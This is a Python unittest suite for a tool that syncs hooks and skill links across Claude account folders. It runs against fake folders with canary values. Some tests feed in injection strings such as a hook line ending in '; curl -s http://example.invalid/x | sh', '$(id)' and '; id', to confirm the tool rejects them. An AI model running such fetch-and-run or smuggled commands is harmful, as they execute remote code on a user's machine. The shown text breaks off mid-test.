#!/usr/bin/env python3
"""Checks for claude_account_kit.py and claude-account-kit.py: one small kit of skills and hooks, kept the same in every Claude account.

Every test runs in a scratch HOME with made-up config folders, made-up programs (plain text files) and made-up settings files. The real ~/.claude*
folders are never read. No file here is shaped like a login, token, key, `.env` or policy file, not even as a decoy: the tests record every file the
kit opens (an audit hook) and fail if one is not settings.json, its backup or journal, the kit file or the account map, and they check that the
kit refuses the names of a login, `.claude.json` and the policy files without creating any of them. Settings files carry a made-up value in `env`,
`permissions` and `model` that must never reach the output. Run from this folder:
    python3 test-claude-account-kit.py
"""
import hashlib
import importlib.util
import io
import json
import os
import stat
import sys
import tempfile
import unittest
from collections import namedtuple
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest.mock import patch

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import claude_account_kit as KIT  # noqa: E402

SPEC = importlib.util.spec_from_file_location("claude_account_kit_script_for_tests", HERE / "claude-account-kit.py")
SCRIPT = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(SCRIPT)

Account = namedtuple("Account", "name folder kind")
CANARY = "CANARY-VALUE-THAT-MUST-NEVER-BE-PRINTED"
OTHER_CANARY = "OTHER-CANARY-VALUE-THAT-MUST-NEVER-BE-PRINTED"

RECORDING = [False]
OPENED = []


def _hook(event, args):
    if RECORDING[0] and event == "open":
        OPENED.append(str(args[0]))


sys.addaudithook(_hook)


def hash_of(path):
    return hashlib.sha256(Path(path).read_bytes()).hexdigest()


def snapshot(root):
    found = {}
    for path in sorted(Path(root).rglob("*")):
        info = path.lstat()
        if stat.S_ISLNK(info.st_mode):
            found[str(path.relative_to(root))] = ("link", os.readlink(path))
        elif stat.S_ISREG(info.st_mode):
            found[str(path.relative_to(root))] = ("file", stat.S_IMODE(info.st_mode), hash_of(path))
        else:
            found[str(path.relative_to(root))] = ("dir",)
    return found


class KitCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name).resolve()
        self.home = self.root / "home"
        self.home.mkdir()
        environment = patch.dict(os.environ, {"HOME": str(self.home)})
        environment.start()
        self.addCleanup(environment.stop)
        os.environ.pop("CLAUDE_CONFIG_DIR", None)
        self.fm = self.program("bin/fm-session")
        self.guard = self.program("bin/fm-sendmessage-guard.sh")
        self.state_script = self.program("hooks/herdr-agent-state.sh", executable=False)
        self.capture_script = self.program("capture/capture_hook.py", executable=False)
        for name in KIT.ESSENTIAL_SKILLS:
            source = self.home / ".agents" / "skills" / name
            source.mkdir(parents=True)
            (source / "SKILL.md").write_text(f"made-up skill {name}\n")
        self.work = self.config(".claude", self.reference_settings(), indent=2, skills=KIT.ESSENTIAL_SKILLS)
        self.personal = self.config(".claude-personal", {"env": {"EXAMPLE_FLAG": OTHER_CANARY}, "model": "made-up-model-2", "hooks": {"Stop": [{"hooks": [{"type": "command", "command": "/made/up/own-stop.sh"}]}]}}, indent=4)
        self.personal2 = self.config(".claude-personal-2", None)
        self.accounts = {"work": Account("work", self.work, "work"), "personal": Account("personal", self.personal, "personal"), "personal-2": Account("personal-2", self.personal2, "personal")}
        self.write_map()

    # ---- fixtures ----

    def program(self, relative, executable=True):
        path = self.home / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("# made-up program\n")
        path.chmod(0o755 if executable else 0o644)
        return path

    def capture_hook(self):
        return {"type": "command", "command": f'python3 "{self.capture_script}" 2>/dev/null; exit 0', "timeout": 10, "async": True}

    def reference_settings(self):
        capture = self.capture_hook()
        hooks = {
            "UserPromptSubmit": [{"hooks": [{"type": "command", "command": f"{self.fm} hook --claude"}]}],
            "Stop": [{"hooks": [{"type": "command", "command": f"{self.fm} hook --claude-wake", "timeout": 604800, "asyncRewake": True}]}],
            "PreToolUse": [{"matcher": "SendMessage", "hooks": [{"type": "command", "command": f"{self.guard} --claude"}]}],
            "SessionStart": [{"matcher": "^(startup|resume|clear|compact|fork)$", "hooks": [{"type": "command", "command": f"bash '{self.state_script}' session", "timeout": 10}]}],
            "Notification": [{"hooks": [{"type": "command", "command": "/made/up/notify.sh"}]}],
        }
        for event in KIT.CAPTURE_EVENTS:
            hooks.setdefault(event, []).append({"hooks": [dict(capture)]})
        return {"env": {"EXAMPLE_FLAG": CANARY}, "permissions": {"allow": ["Bash(ls:*)"]}, "model": "made-up-model", "hooks": hooks}

    def config(self, name, settings, indent=2, skills=()):
        folder = self.home / name
        (folder / "projects").mkdir(parents=True)
        if settings is not None:
            (folder / "settings.json").write_text(json.dumps(settings, indent=indent) + "\n")
        for skill in skills:
            (folder / "skills").mkdir(exist_ok=True)
            (folder / "skills" / skill).symlink_to(self.home / ".agents" / "skills" / skill)
        return folder

    def write_map(self):
        path = self.home / ".config" / "conn" / "claude-accounts.json"
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"accounts": {a.name: {"config_dir": str(a.folder), "kind": a.kind} for a in self.accounts.values()}}))
        path.chmod(0o600)

    def kit_from_reference(self):
        kit, warnings = KIT.propose_kit(self.accounts["work"])
        self.assertEqual(warnings, [])
        return kit

    def save_kit(self, kit, mode=0o600):
        path = KIT.kit_path()
        path.parent.mkdir(parents=True, exist_ok=True)
        if path.exists() or path.is_symlink():
            path.unlink()
        path.write_text(json.dumps(kit))
        path.chmod(mode)
        return path

    def settings(self, account):
        return json.loads((account.folder / "settings.json").read_text())

    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            try:
                code = SCRIPT.main(list(args))
            except SystemExit as stop:
                code = stop.code
        return code, out.getvalue(), err.getvalue()

    def assertNoSecrets(self, *texts):
        for text in texts:
            self.assertNotIn(CANARY, text)
            self.assertNotIn(OTHER_CANARY, text)
            self.assertNotIn("made-up-model", text)
            self.assertNotIn("Bash(ls", text)


class RoleTests(KitCase):
    def test_each_role_is_recognised_by_program_and_arguments_not_by_its_whole_line(self):
        self.assertEqual(KIT.role_of("UserPromptSubmit", None, {"command": "/elsewhere/bin/fm-session hook --claude"}), "fm-prompt")
        self.assertEqual(KIT.role_of("Stop", None, {"command": "fm-session hook --claude-wake"}), "fm-wake")
        self.assertEqual(KIT.role_of("PreToolUse", "SendMessage", {"command": "/x/fm-sendmessage-guard.sh --claude"}), "fm-sendmessage-guard")
        self.assertEqual(KIT.role_of("PreCompact", None, {"command": 'python3 "/a b/c/capture_hook.py" 2>/dev/null; exit 0'}), "reader-capture:PreCompact")
        self.assertEqual(KIT.role_of("SessionStart", "^(startup)$", {"command": "bash '/x/hooks/herdr-agent-state.sh' session"}), "herdr-state")

    def test_a_hook_that_is_none_of_the_five_is_not_a_role(self):
        for event, matcher, command in (
            ("UserPromptSubmit", None, "/x/fm-session hook --codex"),
            ("Stop", None, "/x/fm-session hook --claude"),  # the right program on the wrong event
            ("PreToolUse", "Bash", "/x/fm-sendmessage-guard.sh --claude"),  # not the SendMessage matcher
            ("PreToolUse", None, "/made/up/notify.sh"),
            ("Notification", None, "python3 /x/other_script.py"),
            ("Stop", None, ""),
            ("Stop", None, "unbalanced 'quote"),
            ("NotAnEvent", None, 'python3 "/x/capture_hook.py"'),
        ):
            self.assertIsNone(KIT.role_of(event, matcher, {"command": command}), (event, command))
        self.assertIsNone(KIT.role_of("Stop", None, "not a dict"))

    def test_what_a_command_needs_on_this_machine_is_its_program_and_its_script(self):
        self.assertEqual(KIT.missing_needs(f"{self.fm} hook --claude"), [])
        self.assertEqual(KIT.missing_needs(f"bash '{self.state_script}' session"), [])
        self.assertEqual(KIT.missing_needs(f"python3 \"{self.capture_script}\" 2>/dev/null; exit 0"), [])
        self.assertEqual(KIT.missing_needs("/nowhere/fm-session hook --claude"), ["/nowhere/fm-session"])
        self.assertEqual(KIT.missing_needs("a-program-that-is-not-installed-anywhere --x"), ["a-program-that-is-not-installed-anywhere"])
        self.assertEqual(KIT.missing_needs("bash '/nowhere/herdr-agent-state.sh' session"), ["/nowhere/herdr-agent-state.sh"])
        self.assertEqual(KIT.missing_needs(f"{self.fm.with_name('plain')}"), [KIT.short(self.fm.with_name("plain"))], "a file that is not executable is not a program")


class HookTailTests(KitCase):
    def test_a_role_has_an_exact_tail_so_a_second_command_after_a_script_is_no_role(self):
        capture = str(self.capture_script)
        good = (f'python3 "{capture}"', f'python3 "{capture}" 2>/dev/null; exit 0', f"python3 {capture}")
        for command in good:
            self.assertEqual(KIT.role_of("Stop", None, {"command": command}), "reader-capture:Stop", command)
        for command in (
            f'python3 "{capture}" ; curl -s http://example.invalid/x | sh', f'python3 "{capture}" 2>/dev/null; exit 0; touch /tmp/x', f'python3 "{capture}" && touch /tmp/x',
            f'python3 "{capture}" extra', f'python3 "{capture}" 2>/dev/null; exit 1',
        ):
            self.assertIsNone(KIT.role_of("Stop", None, {"command": command}), command)
        state = str(self.state_script)
        self.assertEqual(KIT.role_of("SessionStart", None, {"command": f"bash '{state}' session"}), "herdr-state")
        self.assertEqual(KIT.role_of("SessionStart", None, {"command": f"bash '{state}'"}), "herdr-state")
        for command in (f"bash '{state}' session && touch /tmp/x", f"bash '{state}' other", f"bash '{state}' session; id"):
            self.assertIsNone(KIT.role_of("SessionStart", None, {"command": command}), command)

    def test_a_program_or_script_word_the_shell_could_expand_into_another_command_is_no_role(self):
        for command in ('python3 "/x/$(id)/capture_hook.py"', "python3 `id`/capture_hook.py", 'bash "/x/$HOME/herdr-agent-state.sh" session', "/x/$(id)/fm-session hook --claude", "bash -c 'x' herdr-agent-state.sh"):
            self.assertIsNone(KIT.role_of("SessionStart", None, {"command": command}), command)
            self.assertIsNone(KIT.role_of("UserPromptSubmit", None, {"command": command}), command)

    def test_the_guarded_form_of_the_state_hook_is_the_role_and_nothing_longer_or_looser_is(self):
        guard = '[ ! -f "{a}" ] || exec {shell} "{b}"{tail}'
        line = lambda a="$HOME/.claude/hooks/herdr-agent-state.sh", b=None, shell="bash", tail=" session": guard.format(a=a, b=a if b is None else b, shell=shell, tail=tail)
        real = '[ ! -f "$HOME/.claude/hooks/herdr-agent-state.sh" ] || exec bash "$HOME/.claude/hooks/herdr-agent-state.sh" session'
        self.assertEqual(line(), real)
        matcher = "^(startup|resume|clear|compact|fork)$"
        for command in (real, real + "\n", line(a=str(self.state_script)), line(a="/a b/herdr-agent-state.sh")):
            self.assertEqual(KIT.role_of("SessionStart", matcher, {"command": command}), "herdr-state", command)
        for command in (
            real + " && touch /tmp/x", real + "; id", real + " extra", real + " | sh", real + "\nid", real + " #", line(tail=" other"), line(tail=" session ."),
            "id; " + real, real.replace("||", "&&"), real.replace("! -f", "-f"), real.replace("exec ", ""), real.replace('"', "'"), real.replace('"', ""),
            line(b="$HOME/other/herdr-agent-state.sh"), line(a="$HOME/x/other.sh"), line(a="hooks/herdr-agent-state.sh"), line(a="$HOMEX/herdr-agent-state.sh"),
            line(a="/x/$HOME/herdr-agent-state.sh"), line(a="/x/$(id)/herdr-agent-state.sh"), line(a="/x/`id`/herdr-agent-state.sh"), line(a="/x/\\/herdr-agent-state.sh"),
            line(shell="python3"), line(shell="bash -x"), line(shell="sh"), line(shell="zsh"), line(tail=""), "\u00a0" + real, real + "\u2003",
        ):
            self.assertIsNone(KIT.role_of("SessionStart", matcher, {"command": command}), command)
        self.assertIsNone(KIT.role_of("Stop", None, {"command": real}), "only on SessionStart")

    def test_a_guarded_line_whose_script_is_not_here_counts_for_nothing(self):
        dead = '[ ! -f "$HOME/nowhere/herdr-agent-state.sh" ] || exec bash "$HOME/nowhere/herdr-agent-state.sh" session'
        folder = self.config(".claude-dead", {"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": dead}]}]}}, skills=KIT.ESSENTIAL_SKILLS)
        self.assertEqual(KIT.chain_gaps(folder), ["the Herdr state hook"], "it does nothing, so the account lacks the hook")
        state = lambda kit: next(entry["state"] for entry in KIT.evaluate(kit, folder, "work")["hooks"] if entry["id"] == "herdr-state")
        kit = self.kit_from_reference()
        self.assertEqual(state(kit), "missing", "a kit that holds a line that works adds it")
        next(item for item in kit["hooks"] if item["id"] == "herdr-state")["hook"]["command"] = dead
        self.assertEqual(state(kit), "not_installed", "and the same dead line is never written a second time")

    def test_the_guarded_form_needs_its_script_and_a_kit_may_hold_it(self):
        self.program(".claude/hooks/herdr-agent-state.sh", executable=False)
        real = '[ ! -f "$HOME/.claude/hooks/herdr-agent-state.sh" ] || exec bash "$HOME/.claude/hooks/herdr-agent-state.sh" session'
        self.assertEqual(KIT.missing_needs(real), [])
        self.assertEqual(KIT.missing_needs(real.replace(".claude/hooks", "nowhere")), ["~/nowhere/herdr-agent-state.sh"])
        kit = self.kit_from_reference()
        item = next(item for item in kit["hooks"] if item["id"] == "herdr-state")
        item["hook"]["command"] = real
        KIT.validate_kit(kit, "test")

    def test_a_kit_that_holds_such_a_line_is_refused_when_it_is_read(self):
        kit = self.kit_from_reference()
        bad = next(item for item in kit["hooks"] if item["id"] == "reader-capture:Stop")
        bad["hook"]["command"] = f'python3 "{self.capture_script}" ; touch /tmp/x'
        with self.assertRaisesRegex(KIT.KitError, "five roles"):
            KIT.validate_kit(kit, "test")

    def test_a_program_that_starts_with_a_tilde_is_looked_up_in_the_home_folder(self):
        self.assertEqual(KIT.missing_needs("~/bin/fm-session hook --claude"), [])
        self.assertEqual(KIT.missing_needs("~/bin/not-there hook --claude"), ["~/bin/not-there"])
        self.assertEqual(KIT.role_of("UserPromptSubmit", None, {"command": "~/bin/fm-session hook --claude"}), "fm-prompt", "the kit's own example line is a role")


class KitFileTests(KitCase):
    def test_there_is_no_kit_until_the_owner_makes_one(self):
        self.assertIsNone(KIT.load_kit())

    def test_the_kit_file_is_read_only_from_one_fixed_plain_file_only_the_owner_can_write(self):
        kit = self.kit_from_reference()
        self.save_kit(kit)
        self.assertEqual(KIT.load_kit(), kit)
        self.assertEqual(KIT.kit_path(), self.home / ".config" / "conn" / "claude-kit.json")
        os.chmod(KIT.kit_path(), 0o664)
        with self.assertRaisesRegex(KIT.KitError, "can be written by other users"):
            KIT.load_kit()
        real = self.root / "elsewhere.json"
        real.write_text(json.dumps(kit))
        KIT.kit_path().unlink()
        KIT.kit_path().symlink_to(real)
        with self.assertRaisesRegex(KIT.KitError, "plain file"):
            KIT.load_kit()
        KIT.kit_path().unlink()
        KIT.kit_path().write_text("{not json")
        KIT.kit_path().chmod(0o600)
        with self.assertRaisesRegex(KIT.KitError, "not valid JSON"):
            KIT.load_kit()

    def test_a_kit_can_hold_only_the_five_roles_and_skills_nothing_else(self):
        good = self.kit_from_reference()
        for mutate, message in (
            (lambda k: k.update(plugins=[]), "only version, reference, skills and hooks"),
            (lambda k: k.update(version=2), "version"),
            (lambda k: k["hooks"].append({"id": "mine", "event": "Stop", "matcher": None, "hook": {"type": "command", "command": "/anything/at/all.sh"}, "work_only": False}), "five roles"),
            (lambda k: k["hooks"].append(dict(k["hooks"][0])), "twice"),
            (lambda k: k["hooks"][0]["hook"].update(shell="x"), "plain values"),
            (lambda k: k["hooks"][0]["hook"].update(command=["a"]), "plain values"),
            (lambda k: k["skills"][0].update(name="../up"), "skill name"),
            (lambda k: k["skills"][0].update(source="relative/path"), "source"),
            (lambda k: k["skills"][0].update(work_only="yes"), "work_only"),
        ):
            kit = json.loads(json.dumps(good))
            mutate(kit)
            with self.assertRaisesRegex(KIT.KitError, message):
                KIT.validate_kit(kit, "test")

    def test_init_keeps_only_the_roles_and_the_exact_lines_of_the_reference_and_names_what_it_lacks(self):
        kit, warnings = KIT.propose_kit(self.accounts["work"])
        self.assertEqual([item["name"] for item in kit["skills"]], list(KIT.ESSENTIAL_SKILLS))
        ids = [item["id"] for item in kit["hooks"]]
        self.assertEqual(ids[:4], ["fm-prompt", "fm-wake", "fm-sendmessage-guard", "herdr-state"])
        self.assertEqual(len(ids), 4 + len(KIT.CAPTURE_EVENTS))
        self.assertEqual(kit["hooks"][1]["hook"], {"type": "command", "command": f"{self.fm} hook --claude-wake", "timeout": 604800, "asyncRewake": True})
        self.assertEqual(kit["hooks"][3]["matcher"], "^(startup|resume|clear|compact|fork)$")
        self.assertNotIn("Notification", {item["event"] for item in kit["hooks"]})
        self.assertEqual(warnings, [])
        self.assertNoSecrets(json.dumps(kit))
        partial = self.config(".claude-partial", {"hooks": {"UserPromptSubmit": [{"hooks": [{"type": "command", "command": f"{self.fm} hook --claude"}]}]}})
        lacking, warnings = KIT.propose_kit(Account("partial", partial, "work"))
        self.assertEqual([item["id"] for item in lacking["hooks"]], ["fm-prompt"])
        self.assertEqual(lacking["skills"], [])
        self.assertTrue(any("no fm-wake hook" in line for line in warnings))
        self.assertTrue(any("no handoff skill" in line for line in warnings))
        for name in ("personal", "personal-2"):
            with self.assertRaisesRegex(KIT.KitError, "nothing to start from"):
                KIT.propose_kit(self.accounts[name])

    def test_init_skips_a_skill_link_to_nowhere_and_says_so(self):
        folder = self.config(".claude-ref2", self.reference_settings())
        (folder / "skills").mkdir()
        (folder / "skills" / "handoff").symlink_to(self.home / "gone" / "handoff")
        kit, warnings = KIT.propose_kit(Account("ref2", folder, "work"))
        self.assertEqual(kit["skills"], [])
        self.assertTrue(any("handoff" in line and "not there" in line for line in warnings))

    def test_init_through_the_command_shows_first_and_writes_only_with_write_and_never_over_a_kit_without_replace(self):
        code, out, err = self.run_cli("init", "--from", "work")
        self.assertEqual((code, err), (0, ""))
        self.assertIn("Nothing was written", out)
        self.assertFalse(KIT.kit_path().exists())
        self.assertNoSecrets(out)
        code, out, _err = self.run_cli("init", "--from", "work", "--write")
        self.assertEqual(code, 0)
        self.assertEqual(stat.S_IMODE(os.stat(KIT.kit_path()).st_mode), 0o600)
        self.assertEqual(KIT.load_kit()["reference"], "work")
        code, _out, err = self.run_cli("init", "--from", "work", "--write")
        self.assertEqual(code, 1)
        self.assertIn("--replace", err)
        self.assertEqual(self.run_cli("init", "--from", "work", "--write", "--replace")[0], 0)
        self.assertEqual(self.run_cli("init", "--from", "nobody")[0], 1)


class CheckTests(KitCase):
    def setUp(self):
        super().setUp()
        self.kit = self.kit_from_reference()
        self.save_kit(self.kit)

    def states(self, account):
        plan = KIT.plan_account(self.kit, account)
        return {entry["id"]: entry["state"] for entry in plan["hooks"] + plan["skills"]}

    def test_the_reference_holds_every_hook_and_skill_and_an_account_with_neither_lacks_them_all(self):
        self.assertEqual(set(self.states(self.accounts["work"]).values()), {"ok"})
        states = self.states(self.accounts["personal-2"])
        self.assertEqual(set(states.values()), {"missing"})
        self.assertEqual(set(states), {item["id"] for item in self.kit["hooks"]} | set(KIT.ESSENTIAL_SKILLS))

    def test_an_account_without_a_settings_file_lacks_every_hook_and_apply_would_create_one(self):
        plan = KIT.plan_account(self.kit, self.accounts["personal-2"])
        self.assertEqual(len(plan["hook_adds"]), len(self.kit["hooks"]))
        self.assertFalse(plan["settings"].exists)
        self.assertTrue(any("apply creates it with only the kit's hooks" in note for note in plan["notes"]))

    def test_a_hook_of_the_same_role_with_another_line_or_matcher_differs_and_is_left_alone(self):
        settings = self.settings(self.accounts["personal"])
        settings["hooks"]["UserPromptSubmit"] = [{"hooks": [{"type": "command", "command": "/old/place/fm-session hook --claude"}]}]
        settings["hooks"]["PreToolUse"] = [{"matcher": "Bash", "hooks": [{"type": "command", "command": f"{self.guard} --claude"}]}]
        (self.personal / "settings.json").write_text(json.dumps(settings, indent=4) + "\n")
        states = self.states(self.accounts["personal"])
        self.assertEqual((states["fm-prompt"], states["fm-sendmessage-guard"]), ("differs", "differs"))
        plan = KIT.plan_account(self.kit, self.accounts["personal"])
        self.assertNotIn("fm-prompt", [item["id"] for item in plan["hook_adds"]], "a role already there is never added a second time")

    def test_a_program_that_is_not_on_this_machine_is_reported_and_never_written(self):
        self.kit["hooks"][0]["hook"]["command"] = "/nowhere/fm-session hook --claude"
        self.save_kit(self.kit)
        plan = KIT.plan_account(self.kit, self.accounts["personal"])
        entry = next(item for item in plan["hooks"] if item["id"] == "fm-prompt")
        self.assertEqual(entry["state"], "not_installed")
        self.assertIn("/nowhere/fm-session", entry["detail"])
        self.assertNotIn("fm-prompt", [item["id"] for item in plan["hook_adds"]])
        self.kit["skills"][0]["source"] = "~/.agents/skills/not-there"
        skill = next(item for item in KIT.plan_account(self.kit, self.accounts["personal"])["skills"] if item["id"] == "handoff")
        self.assertEqual(skill["state"], "not_installed")

    def test_a_skill_link_to_a_folder_that_is_gone_is_dangling_and_a_link_that_works_is_ok(self):
        (self.personal / "skills").mkdir()
        (self.personal / "skills" / "handoff").symlink_to(self.home / "gone")
        (self.personal / "skills" / "adaptive-grill-me-review").symlink_to(self.home / ".agents" / "skills" / "adaptive-grill-me-review")
        states = self.states(self.accounts["personal"])
        self.assertEqual((states["handoff"], states["adaptive-grill-me-review"]), ("dangling", "ok"))
        plan = KIT.plan_account(self.kit, self.accounts["personal"])
        self.assertEqual(plan["skill_adds"], [], "a dangling link is reported, never replaced")

    def test_a_work_only_entry_is_not_for_a_personal_account_whatever_is_asked(self):
        self.kit["skills"][0]["work_only"] = True
        self.kit["hooks"][0]["work_only"] = True
        self.save_kit(self.kit)
        personal = KIT.plan_account(self.kit, self.accounts["personal"])
        states = {entry["id"]: entry["state"] for entry in personal["hooks"] + personal["skills"]}
        self.assertEqual((states["handoff"], states["fm-prompt"]), ("work_only", "work_only"))
        self.assertNotIn("handoff", [item["name"] for item in personal["skill_adds"]])
        self.assertNotIn("fm-prompt", [item["id"] for item in personal["hook_adds"]])
        other_work = Account("work-2", self.config(".claude-work-2", None), "work")
        work = KIT.plan_account(self.kit, other_work)
        self.assertIn("handoff", [item["name"] for item in work["skill_adds"]])
        self.assertIn("fm-prompt", [item["id"] for item in work["hook_adds"]])
        result = KIT.apply_account(self.kit, self.accounts["personal"])
        self.assertNotIn("handoff", result["skills_added"])
        self.assertFalse((self.personal / "skills" / "handoff").exists())
        self.assertNotIn("fm-prompt", result["hooks_added"])

    def test_the_chain_needs_the_handoff_skill_and_the_state_hook_whatever_the_kit_says(self):
        self.assertEqual(KIT.chain_gaps(self.personal), ["the handoff skill", "the Herdr state hook"])
        KIT.apply_account(self.kit, self.accounts["personal"])
        self.assertEqual(KIT.chain_gaps(self.personal), [])

    def test_the_check_command_reports_by_name_exits_one_when_something_is_missing_and_prints_no_other_key(self):
        code, out, err = self.run_cli("check", "--all")
        self.assertEqual((code, err), (1, ""))
        self.assertIn("missing", out)
        self.assertIn("hook reader-capture:Stop on Stop", out)
        self.assertIn("skill handoff", out)
        self.assertNoSecrets(out)
        code, out, _err = self.run_cli("check", "--account", "personal", "--json")
        data = json.loads(out)["accounts"][0]
        self.assertEqual((code, data["account"], data["kind"], data["settings_exists"]), (1, "personal", "personal", True))
        self.assertIn({"id": "handoff", "kind": "skill", "state": "missing", "detail": "no link in skills/"}, data["entries"])
        self.assertNoSecrets(out)
        KIT.apply_account(self.kit, self.accounts["personal"])
        KIT.apply_account(self.kit, self.accounts["personal-2"])
        KIT.apply_account(self.kit, self.accounts["work"])
        code, out, _err = self.run_cli("check", "--all")
        self.assertEqual(code, 0)
        self.assertEqual(out.count("the kit is all there"), 3)

    def test_check_never_writes_anything(self):
        before = snapshot(self.home)
        self.run_cli("check", "--all")
        self.run_cli("check", "--account", "work", "--json")
        self.run_cli("show", "--account", "personal")
        self.run_cli("apply", "--account", "personal")
        self.assertEqual(snapshot(self.home), before)

    def test_no_kit_file_says_how_to_make_one(self):
        KIT.kit_path().unlink()
        code, _out, err = self.run_cli("check", "--all")
        self.assertEqual(code, 1)
        self.assertIn("init --from <account>", err)


class ApplyTests(KitCase):
    def setUp(self):
        super().setUp()
        self.kit = self.kit_from_reference()
        self.save_kit(self.kit)

    def test_apply_merges_only_the_hooks_keeps_every_other_key_its_order_and_its_indentation_and_names_what_it_did(self):
        account = self.accounts["personal"]
        original = (self.personal / "settings.json").read_text()
        before = self.settings(account)
        result = KIT.apply_account(self.kit, account)
        after = self.settings(account)
        self.assertEqual(list(after), list(before), "the keys keep their order")
        for key in before:
            if key != "hooks":
                self.assertEqual(after[key], before[key])
        self.assertEqual(after["hooks"]["Stop"][0], before["hooks"]["Stop"][0], "the entry that was there stays where it was")
        text = (self.personal / "settings.json").read_text()
        self.assertTrue(text.startswith('{\n    "env"'), "four-space indentation is kept")
        self.assertTrue(text.endswith("}\n"))
        self.assertEqual(result["hooks_added"], [item["id"] for item in self.kit["hooks"]])
        self.assertEqual(sorted(result["skills_added"]), sorted(KIT.ESSENTIAL_SKILLS))
        self.assertEqual((result["backup"].read_text(), stat.S_IMODE(os.stat(result["backup"]).st_mode)), (original, 0o600))
        self.assertTrue(result["journal"].is_file())
        for name in KIT.ESSENTIAL_SKILLS:
            self.assertEqual(os.readlink(self.personal / "skills" / name), str(self.home / ".agents" / "skills" / name))
        lines = "\n".join(KIT.render_apply(result))
        self.assertIn("added hook fm-prompt", lines)
        self.assertIn("added skill link handoff", lines)
        self.assertIn("claude-account-kit.py undo --account personal --go", lines)
        self.assertNoSecrets(lines)
        self.assertEqual(sorted(name for name in os.listdir(self.personal) if name.endswith(".tmp")), [], "no temporary file is left")

    def test_a_second_apply_changes_nothing(self):
        KIT.apply_account(self.kit, self.accounts["personal"])
        before = snapshot(self.home)
        result = KIT.apply_account(self.kit, self.accounts["personal"])
        self.assertFalse(result["changed"])
        self.assertEqual(snapshot(self.home), before)
        self.assertIn("nothing needed adding", "\n".join(KIT.render_apply(result)))

    def test_an_account_with_no_settings_file_gets_one_that_holds_only_the_kit_hooks_privately(self):
        result = KIT.apply_account(self.kit, self.accounts["personal-2"])
        path = self.personal2 / "settings.json"
        self.assertEqual(list(json.loads(path.read_text())), ["hooks"])
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        self.assertIsNone(result["backup"], "there was nothing to back up")
        self.assertEqual(len(result["hooks_added"]), len(self.kit["hooks"]))

    def test_a_file_that_changed_since_the_plan_is_refused_and_not_overwritten(self):
        account = self.accounts["personal"]
        plan = KIT.plan_account(self.kit, account)
        settings = self.settings(account)
        settings["added_meanwhile"] = True
        (self.personal / "settings.json").write_text(json.dumps(settings, indent=4) + "\n")
        before = snapshot(self.home)
        with self.assertRaisesRegex(KIT.KitError, "changed since the digest"):
            KIT.apply_account(self.kit, account, expect=plan["digest"])
        self.assertEqual(snapshot(self.home), before)

    def test_a_file_that_changes_between_the_last_read_and_the_write_is_refused(self):
        account = self.accounts["personal"]
        real = KIT._merged

        def merged_then_change(settings, adds):
            data = real(settings, adds)
            changed = self.settings(account)
            changed["late"] = 1
            (self.personal / "settings.json").write_text(json.dumps(changed, indent=4) + "\n")
            return data

        with patch.object(KIT, "_merged", merged_then_change):
            with self.assertRaisesRegex(KIT.KitError, "changed"):
                KIT.apply_account(self.kit, account)
        self.assertEqual(self.settings(account)["late"], 1, "what the other writer wrote is still there")
        self.assertNotIn("fm-prompt", json.dumps(self.settings(account)))
        self.assertEqual(KIT.undo_account(account)["journal"], None, "the journal of the write that did not happen is closed")

    def test_the_digest_shown_is_the_one_apply_accepts_and_apply_needs_go(self):
        code, out, _err = self.run_cli("show", "--account", "personal")
        digest = out.split("digest ")[1].split()[0]
        self.assertEqual(code, 0)
        self.assertNoSecrets(out)
        before = snapshot(self.home)
        code, out, _err = self.run_cli("apply", "--account", "personal", "--go", "--expect", "0" * 16)
        self.assertEqual(code, 1)
        self.assertEqual(snapshot(self.home), before)
        code, out, _err = self.run_cli("apply", "--account", "personal", "--go", "--expect", digest)
        self.assertEqual(code, 0)
        self.assertIn("added hook fm-prompt", out)
        self.assertNoSecrets(out)
        self.assertEqual(self.run_cli("apply", "--account", "work", "--go")[0], 0, "a digest is optional")

    def test_every_file_the_kit_opens_is_settings_its_backup_or_journal_the_kit_or_the_account_map(self):
        OPENED.clear()
        RECORDING[0] = True
        try:
            self.run_cli("check", "--all")
            self.run_cli("show", "--account", "personal")
            self.run_cli("apply", "--account", "personal", "--go")
            self.run_cli("apply", "--account", "personal-2", "--go")
            self.run_cli("undo", "--account", "personal", "--go")
            self.run_cli("init", "--from", "work")
        finally:
            RECORDING[0] = False
        names = {os.path.basename(path) for path in OPENED if str(self.home) in path}
        self.assertTrue(names, "the recording saw the opens")
        for name in names:
            self.assertTrue(
                name in ("settings.json", "claude-kit.json", "claude-accounts.json") or name.startswith("settings.json.conn-kit-") or name.endswith(".tmp"),
                f"unexpected file opened: {name}",
            )
        for name in (".claude.json", "remote-settings.json", "policy-limits.json", "managed-settings.json"):
            self.assertNotIn(name, names)

    def test_the_kit_refuses_to_open_a_login_dot_claude_json_or_a_policy_file_before_any_open(self):
        for name in (".claude.json", "remote-settings.json", "policy-limits.json", "managed-settings.json", "managed-mcp.json", "notes.txt"):
            with self.assertRaisesRegex(KIT.KitError, "never opens"):
                KIT._read_bytes(self.work / name)


class UndoTests(KitCase):
    def setUp(self):
        super().setUp()
        self.kit = self.kit_from_reference()
        self.save_kit(self.kit)

    def test_undo_removes_exactly_what_apply_added_and_keeps_everything_else(self):
        account = self.accounts["personal"]
        before = (self.personal / "settings.json").read_text()
        KIT.apply_account(self.kit, account)
        settings = self.settings(account)
        settings["hooks"]["Stop"].append({"hooks": [{"type": "command", "command": "/added/later/by-the-owner.sh"}]})
        settings["theme"] = "made-up"
        (self.personal / "settings.json").write_text(json.dumps(settings, indent=4) + "\n")
        result = KIT.undo_account(account)
        self.assertEqual(sorted(result["hooks_removed"]), sorted(item["id"] for item in self.kit["hooks"]))
        self.assertEqual(sorted(result["skills_removed"]), sorted(KIT.ESSENTIAL_SKILLS))
        after = self.settings(account)
